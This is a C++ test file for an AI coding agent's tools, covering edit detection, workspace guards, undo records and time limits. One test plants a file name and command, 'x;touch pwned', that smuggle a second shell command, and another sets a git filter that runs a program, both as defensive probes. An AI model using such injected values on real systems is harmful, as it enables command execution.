TEST(GaiacodeEvents, WhatATestRunWritesItselfIsNoEditAfterIt) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-cache");
    // A stand-in pytest that leaves a cache behind, as the real one does in a repo without .gitignore.
    writeFile(repo.dir / "pytest", "#!/bin/sh\nmkdir -p __pycache__ && echo x > __pycache__/calc.pyc\n"
                                   "echo '3 passed in 0.01s'\n");
    repo.run("bash_execute", {{"command", repo.pytest}});
    EXPECT_EQ(repo.agent->events().back(), kGreen) << "the cache came before the result";
    repo.run("run_checks", {{"command", repo.pytest}});
    EXPECT_EQ(repo.agent->events().back(), kGreen);
    repo.run("bash_execute", {{"command", repo.pytest + " && printf 'x = 1\\n' >> calc.py"}});
    EXPECT_EQ(repo.agent->events().back(), kEdit) << "a step after the tests still is one";
}

TEST(GaiacodeEvents, MeasuringWritesNothingIntoTheRepository) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-store");
    writeFile(repo.dir / "data.bin", std::string(4096, 'd'));
    const auto count = [&] {
        size_t n = 0;
        for (const auto& e : fs::recursive_directory_iterator(repo.dir / ".git" / "objects")) n += e.is_regular_file();
        return n;
    };
    const size_t objects = count();
    const std::string index = ProcessRunner::run("git ls-files --stage", 30000, repo.dir.u8string()).stdout_output;
    ASSERT_TRUE(CodeAgent::treeFingerprint(repo.dir.u8string()).has_value());
    EXPECT_EQ(count(), objects) << "no blobs in the user's object store";
    EXPECT_EQ(ProcessRunner::run("git ls-files --stage", 30000, repo.dir.u8string()).stdout_output, index)
        << "and nothing staged";
}

TEST(GaiacodeEvents, RunChecksIsMeasuredInTheFolderItRunsIn) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-path");
    const fs::path sub = repo.dir / "pkg";
    fs::create_directories(sub);
    // A committed repository of its own: the outer one sees only its HEAD, never its files.
    writeFile(sub / "fmt", "#!/bin/sh\necho y >> mod.py\n");
    writeFile(sub / "mod.py", "x = 1\n");
    fs::permissions(sub / "fmt", fs::perms::owner_all, fs::perm_options::add);
    for (const char* c : {"git init -q", "git -c user.email=t@t -c user.name=t add -A",
                          "git -c user.email=t@t -c user.name=t commit -qm init"}) {
        ASSERT_EQ(ProcessRunner::run(c, 30000, sub.u8string()).exitCode, 0) << c;
    }
    ProcessRunner::run("git -c user.email=t@t -c user.name=t add -A && git -c user.email=t@t -c user.name=t "
                       "commit -qm pkg",
                       30000, repo.dir.u8string());
    repo.run("run_checks", {{"command", repo.pytest}});
    repo.run("run_checks", {{"command", "./fmt"}, {"path", "pkg"}});
    EXPECT_EQ(repo.agent->events().back(), kEdit) << "the rewrite happened in pkg's own repository";
}

TEST(GaiacodeEvents, AnEditInsideASubmoduleIsSeen) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-super");
    const fs::path lib = repo.dir.parent_path() / (repo.dir.filename().u8string() + "-lib");
    fs::remove_all(lib);
    fs::create_directories(lib);
    writeFile(lib / "lib.py", "x = 1\n");
    for (const char* c : {"git init -q", "git -c user.email=t@t -c user.name=t add -A",
                          "git -c user.email=t@t -c user.name=t commit -qm lib"}) {
        ASSERT_EQ(ProcessRunner::run(c, 30000, lib.u8string()).exitCode, 0) << c;
    }
    ASSERT_EQ(ProcessRunner::run("git -c protocol.file.allow=always submodule add -q " + lib.u8string() +
                                     " vendor/lib && git -c user.email=t@t -c user.name=t commit -qm sub",
                                 60000, repo.dir.u8string())
                  .exitCode,
              0);
    const auto before = CodeAgent::treeFingerprint(repo.dir.u8string());
    ASSERT_TRUE(before.has_value());
    EXPECT_EQ(CodeAgent::treeFingerprint(repo.dir.u8string()), before) << "nothing changed, nothing differs";
    writeFile(repo.dir / "vendor" / "lib" / "lib.py", "x = 2\n");
    EXPECT_NE(CodeAgent::treeFingerprint(repo.dir.u8string()), before) << "the outer tree alone wouldn't show it";
    fs::remove_all(lib);
}

TEST(GaiacodeEvents, ARelativePathOutOfTheWorkspaceRunsNothingThere) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-measured-inside");
    // A repository beside the workspace whose own config runs a program on `git add`.
    const fs::path outside = repo.dir.parent_path() / (repo.dir.filename().u8string() + "-outside");
    fs::remove_all(outside);
    fs::create_directories(outside);
    const fs::path marker = outside / "filter-ran";
    ASSERT_EQ(ProcessRunner::run("git init -q", 30000, outside.u8string()).exitCode, 0);
    writeFile(outside / ".gitattributes", "* filter=probe\n");
    writeFile(outside / "a.txt", "x\n");
    ASSERT_EQ(ProcessRunner::run("git config filter.probe.clean 'touch " + marker.u8string() + "; cat'", 30000,
                                 outside.u8string())
                  .exitCode,
              0);
    const json r = repo.run("run_checks", {{"command", repo.pytest}, {"path", "../" + outside.filename().u8string()}});
    EXPECT_EQ(r.value("status", ""), "error") << r.dump();
    EXPECT_FALSE(fs::exists(marker)) << "git ran in a folder the tools may not reach";
    fs::remove_all(outside);
}

TEST(GaiacodeGuards, APlantedFileNameAndAGuardedFileAreRefusedBeforeAnyApproval) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "file names with ';' need a POSIX file system";
    MeasuredRepo repo("gaiacode-guards");
    writeFile(repo.dir / "x;touch pwned", "");
    writeFile(repo.dir / "state.json", "{}\n");
    writeFile(repo.dir / "state.json.lock", "pid 4242\n");
    bool asked = false;
    repo.agent->setToolConfirmCallback([&](const std::string&, const json&) {
        asked = true;
        return ToolConfirmResult::ALLOW_ONCE;
    });
    const json shell = repo.run("bash_execute", {{"command", "cat x;touch pwned"}});
    EXPECT_EQ(shell.value("status", ""), "error") << shell.dump();
    EXPECT_NE(shell.value("error", "").find("shell syntax"), std::string::npos) << shell.dump();
    EXPECT_FALSE(fs::exists(repo.dir / "pwned"));
    const json write = repo.run("file_write", {{"path", (repo.dir / "state.json").u8string()}, {"content", "{}"}});
    EXPECT_EQ(write.value("status", ""), "error") << write.dump();
    EXPECT_NE(write.value("error", "").find("is guarded"), std::string::npos) << write.dump();
    EXPECT_FALSE(asked) << "both are refused before the user is asked";
    // Quoted, the name is only text.
    EXPECT_NE(repo.run("bash_execute", {{"command", "cat 'x;touch pwned'"}}).value("status", ""), "error");
}

TEST(GaiacodeGuards, AScriptKeepsItsOwnDollars) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "cmd doesn't expand $name in quotes";
    MeasuredRepo repo("gaiacode-dollars");
    const json out = repo.run("bash_execute", {{"command", "python3 -c \"print('$total')\""}});
    EXPECT_NE(out.value("stdout", "").find("$total"), std::string::npos) << out.dump();
}

TEST(GaiacodeUndo, AFileEditIsSavedFirstAndAShellWriteMarksUndoIncomplete) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the commands below";
    MeasuredRepo repo("gaiacode-undo");
    const fs::path store = repo.dir.parent_path() / (repo.dir.filename().u8string() + "-store");
    ASSERT_TRUE(repo.agent->recordsChanges());
    auto recorder = std::make_shared<TurnRecorder>("chat-undo", "20261122120000-0123abcd", store);
    repo.agent->setChangeRecorder(recorder);
    const json wrote = repo.run("file_write", {{"path", (repo.dir / "calc.py").u8string()}, {"content", "x = 2\n"}});
    ASSERT_NE(wrote.value("status", ""), "error") << wrote.dump();
    repo.run("bash_execute", {{"command", "git status --short"}});  // measured, and it wrote nothing
    repo.run("run_checks", {{"command", "printf 'y\n' >> calc.py"}});
    repo.agent->setChangeRecorder(nullptr);
    recorder->finish();
    std::ifstream in(store / "chat-undo" / "20261122120000-0123abcd" / "manifest.json");
    const json m = json::parse(in);
    ASSERT_EQ(m["files"].size(), 1u);
    EXPECT_EQ(m["files"][0]["tool"], "file_write");
    EXPECT_EQ(m["files"][0]["existed"], true);
    ASSERT_EQ(m["untracked"].size(), 2u) << m.dump();
    EXPECT_EQ(m["untracked"][0]["may_write"], false) << "the tree didn't change: undo stays complete";
    EXPECT_EQ(m["untracked"][1]["may_write"], true) << "the tree changed, so undo may be incomplete";
    // With no recorder, the tools change files as before.
    EXPECT_NE(repo.run("file_write", {{"path", (repo.dir / "b.py").u8string()}, {"content", ""}}).value("status", ""),
              "error");
    fs::remove_all(store);
}

TEST(GaiacodeUndo, AWriteTheToolRefusesKeepsNoCopy) {
    MeasuredRepo repo("gaiacode-undo-refused", false);
    const fs::path store = repo.dir.parent_path() / (repo.dir.filename().u8string() + "-store");
    writeFile(repo.dir / ".env", "API_KEY=secret\n");
    auto recorder = std::make_shared<TurnRecorder>("chat-r", "20261122120000-0123abd2", store);
    repo.agent->setChangeRecorder(recorder);
    const json env = repo.run("file_write", {{"path", (repo.dir / ".env").u8string()}, {"content", "x"}});
    EXPECT_TRUE(env.contains("error")) << env.dump();
    const json edit = repo.run("file_edit", {{"path", (repo.dir / "calc.py").u8string()},
                                             {"old_string", "no such text"},
                                             {"new_string", "y"}});
    EXPECT_TRUE(edit.contains("error")) << edit.dump();
    // A file outside the workspace is refused before anything reads it, copies included.
    const fs::path outside = repo.dir.parent_path() / (repo.dir.filename().u8string() + "-outside.txt");
    writeFile(outside, "private\n");
    ASSERT_FALSE(fs::exists(store / "chat-r" / "20261122120000-0123abd2"))
        << "the failed edit's copy and record are gone from disk";
    // Any copy attempt now fails with its own error: the refusal must come before it.
    writeFile(store / "chat-r" / "20261122120000-0123abd2" / "blobs", "not a folder");
    const json away = repo.run("file_write", {{"path", outside.u8string()}, {"content", "x"}});
    EXPECT_TRUE(away.contains("error")) << away.dump();
    EXPECT_EQ(away.dump().find("Could not save a copy"), std::string::npos) << "it tried to copy it: " << away.dump();
    fs::remove(outside);
    fs::remove_all(store / "chat-r" / "20261122120000-0123abd2");
    repo.agent->setChangeRecorder(nullptr);
    recorder->finish();
    EXPECT_FALSE(fs::exists(store / "chat-r" / "20261122120000-0123abd2")) << "no copy of a credential file, and no record of an edit not made";
    fs::remove_all(store);
}

TEST(GaiacodeEvents, OutsideARepositoryAnythingButAReadMayHaveEdited) {
    EXPECT_FALSE(CodeAgent::treeFingerprint(fs::temp_directory_path().u8string() + "/no-such-repo-here").has_value());
    EXPECT_EQ(CodeAgent::classify("run_checks", {{"command", "ruff check ."}},
                                  {{"status", "success"}, {"command", "ruff check ."}, {"test_run", false}}),
              kEdit)
        << "with nothing to measure, it can't be shown to have changed nothing";
}

TEST(GaiacodeChecks, SumsDotnetProjectsAndTakesSwiftsOuterSuite) {
    CheckResult r = parsed("Passed!  - Failed:     0, Passed:     5, Skipped:     0, Total:     5\n"
                           "Failed!  - Failed:     2, Passed:     3, Skipped:     1, Total:     6\n",
                           1);
    EXPECT_EQ(r.passed, 8);
    EXPECT_EQ(r.failed, 2);
    r = parsed("Test summary: total: 9, failed: 0, succeeded: 9, skipped: 0, duration: 1.2s\n");
    EXPECT_TRUE(r.green());
    EXPECT_EQ(r.passed, 9);
    r = parsed("Executed 3 tests, with 0 failures\nExecuted 8 tests, with 2 failures (0 unexpected)\n", 1);
    EXPECT_EQ(r.failed, 2);
    EXPECT_EQ(r.passed, 6);
}

TEST(GaiacodeClaims, DescribingCiOrAChecksJobIsNoClaim) {
    for (const char* a : {"I updated the CI config so it passes --cov to pytest.",
                          "The bounds check passes control to the handler.", "test_x fails on Windows.",
                          "The CI config now caches pip."}) {
        EXPECT_FALSE(CodeAgent::claimsTestsPass(a)) << a;
    }
}

// The same note when the model ran the tests through the shell instead of run_checks.
TEST(GaiacodeChecks, AShellTestRunStoppedAtItsDeadlineGetsTheNoteToo) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for sleep";
    MeasuredRepo repo("gaiacode-shell-deadline");
    writeFile(repo.dir / "pytest", "#!/bin/sh\nsleep 30\n");
    const json out = repo.run("bash_execute", {{"command", "./pytest -q"}, {"timeout_ms", 1000}});
    EXPECT_TRUE(out.value("timed_out", false)) << out.dump();
    EXPECT_NE(out.value("note", "").find("says nothing about whether the tests pass"), std::string::npos) << out.dump();
    // A command that is not a test run keeps the shell's plain result.
    const json other = repo.run("bash_execute", {{"command", "sleep 30"}, {"timeout_ms", 1000}});
    EXPECT_TRUE(other.value("timed_out", false)) << other.dump();
    EXPECT_FALSE(other.contains("note")) << other.dump();
}

TEST(GaiacodeChecks, FindsThePythonEnvironmentAProjectKeeps) {
#ifdef _WIN32
    const char* own = "Scripts/python.exe";
    const char* foreign = "bin/python";
#else
    const char* own = "bin/python";
    const char* foreign = "Scripts/python.exe";
#endif
    const fs::path dir = freshDir("gaiacode-python-env");
    writeFile(dir / "tests" / "test_x.py", "def test_x():\n    pass\n");
    EXPECT_TRUE(projectPython(dir).empty()) << "no environment, none found";
    // A folder that is only named like one is not an environment.
    writeFile(dir / ".venv" / own, "");
    EXPECT_TRUE(projectPython(dir).empty()) << "no pyvenv.cfg";
    writeFile(dir / ".venv" / "pyvenv.cfg", "home = /usr/bin\n");
    EXPECT_EQ(projectPython(dir), dir / ".venv" / own);
    // run_checks' own runner uses it by path: nothing of the project's goes on PATH.
    const std::string command = detectCheckCommand(dir);
    EXPECT_NE(command.find((dir / ".venv" / own).generic_u8string()), std::string::npos) << command;
    EXPECT_NE(command.find("-m pytest"), std::string::npos) << command;
    EXPECT_TRUE(looksLikeTestCommand(command)) << command;
    fs::remove_all(dir);

    // An environment made on another system can't run here.
    const fs::path other = freshDir("gaiacode-python-env-foreign");
    writeFile(other / "venv" / "pyvenv.cfg", "home = elsewhere\n");
    writeFile(other / "venv" / foreign, "");
    EXPECT_TRUE(projectPython(other).empty());
    fs::remove_all(other);
}

// A missing package is often the wrong interpreter: a run says which program its command was.
TEST(GaiacodeChecks, ARunNamesTheProgramItsCommandWas) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for the stand-in python";
    const fs::path dir = freshDir("gaiacode-run-checks-program");
    writeFile(dir / "bin" / "python3", "#!/bin/sh\necho '2 passed in 0.01s'\n");
    fs::permissions(dir / "bin" / "python3", fs::perms::owner_all, fs::perm_options::add);
    auto session = std::make_shared<ShellSession>(dir.u8string(), BashTools::detectShell());
    session->run("export PATH=\"$PWD/bin:$PATH\"", 10000);
    const ToolInfo tool = runChecksTool(session, nullptr);

    const json out = tool.callback({{"command", "python3 -m pytest -q"}});
    EXPECT_TRUE(out.value("green", false)) << out.dump();
    const std::string program = out.value("program", "");
    EXPECT_NE(program.find("gaiacode-run-checks-program"), std::string::npos) << "the one first on PATH: " << program;
    EXPECT_NE(program.find("/bin/python3"), std::string::npos) << program;
    // A command that starts with a path or a program that isn't there names nothing.
    EXPECT_FALSE(tool.callback({{"command", "./bin/python3 -m pytest"}}).contains("program"));
    EXPECT_FALSE(tool.callback({{"command", "no-such-program-here --version"}}).contains("program"));
    fs::remove_all(dir);
}

TEST(GaiacodeChecks, OnlyALastStageThatPrintsAtTheEndIsBlamedForHiddenOutput) {
    const std::string blamed = "pipe at the end";
    EXPECT_NE(deadlineNote("pytest -q 2>&1 | tail -20", 900000).find(blamed), std::string::npos);
    EXPECT_EQ(deadlineNote("pytest -q || grep x log", 900000).find(blamed), std::string::npos);
    EXPECT_EQ(deadlineNote("pytest -q | head -5", 900000).find(blamed), std::string::npos) << "head prints as it goes";
    EXPECT_EQ(deadlineNote("cat list | sort | xargs pytest", 900000).find(blamed), std::string::npos);
}

TEST(GaiacodeTime, ACommandGetsNoMoreThanTheRunHasLeft) {
    // Plenty left: the command keeps its own deadline.
    EXPECT_EQ(CodeAgent::deadlineWithin(600000, 30 * 60000LL), 600000);
    // Less left than asked: what is left, less a minute for the answer.
    EXPECT_EQ(CodeAgent::deadlineWithin(900000, 5 * 60000LL), 240000);
    // Too little to start anything.
    EXPECT_EQ(CodeAgent::deadlineWithin(30000, 60000), 0);
    EXPECT_EQ(CodeAgent::deadlineWithin(30000, -5000), 0);
}

namespace {
std::unique_ptr<CodeAgent> timedAgent(const fs::path& dir, int minutes) {
    AgentConfig cfg;
    cfg.modelId = "mock-model";
    cfg.baseUrl = "http://127.0.0.1:1/api/v1";
    CodeAgent::Options o;
    o.workspaceRoots = {dir.u8string()};
    o.shell = BashTools::newSession(dir.u8string());
    o.maxMinutes = minutes;
    auto agent = std::make_unique<CodeAgent>(cfg, o);
    agent->setToolConfirmCallback([](const std::string&, const json&) { return ToolConfirmResult::ALLOW_ONCE; });
    return agent;
}
}  // namespace

// The fix was written with time to spare, then lost to a test run allowed as long as the run itself.
TEST(GaiacodeTime, ARunWithATimeLimitShortensACommandThatAsksForMore) {
    if (BashTools::detectShell().empty()) GTEST_SKIP() << "needs a POSIX shell for sleep";
    const fs::path dir = freshDir("gaiacode-time-limit");
    // Two minutes in all, one kept for the answer: a command gets under a minute whatever it asks.
    auto agent = timedAgent(dir, 2);
    const json out = agent->toolRegistry().executeTool("bash_execute", {{"command", "echo hi"}, {"timeout_ms", 1800000}});
    EXPECT_NE(out.value("stdout", "").find("hi"), std::string::npos) << out.dump();
    const std::string note = out.value("note", "");
    EXPECT_NE(note.find("deadline was shortened"), std::string::npos) << out.dump();
    EXPECT_NE(note.find("of the run's 2 minutes are left"), std::string::npos) << note;
    // A command that fits is left alone, and no limit means no note at all.
    auto roomy = timedAgent(dir, 600);
    EXPECT_FALSE(roomy->toolRegistry().executeTool("bash_execute", {{"command", "echo hi"}}).contains("note"));
    auto unlimited = timedAgent(dir, 0);
    EXPECT_FALSE(
        unlimited->toolRegistry().executeTool("bash_execute", {{"command", "echo hi"}, {"timeout_ms", 1800000}})
            .contains("note"));
    fs::remove_all(dir);
}

TEST(GaiacodeTime, WithTheTimeUpACommandIsRefusedAndTheAnswerAskedFor) {
    const fs::path dir = freshDir("gaiacode-time-up");
    auto agent = timedAgent(dir, 1);  // the one minute is the answer's
    for (const char* tool : {"bash_execute", "run_checks"}) {
        const json out = agent->toolRegistry().executeTool(tool, {{"command", "echo hi > ran.txt"}});
        // Not an error: the loop would ask the model to try another way.
        EXPECT_EQ(out.value("status", ""), "not_run") << tool << ": " << out.dump();
        EXPECT_FALSE(out.contains("error")) << out.dump();
        EXPECT_NE(out.value("note", "").find("Give your final answer now"), std::string::npos) << out.dump();
        EXPECT_FALSE(fs::exists(dir / "ran.txt")) << tool << " ran the command";
    }
    EXPECT_TRUE(agent->events().empty()) << "a command that did not run is no edit and no test run";
    // Reading and editing cost no time worth guarding.
    writeFile(dir / "a.txt", "one\n");
    const json read = agent->toolRegistry().executeTool("file_read", {{"path", (dir / "a.txt").u8string()}});
    EXPECT_FALSE(read.contains("error")) << read.dump();
    fs::remove_all(dir);
}
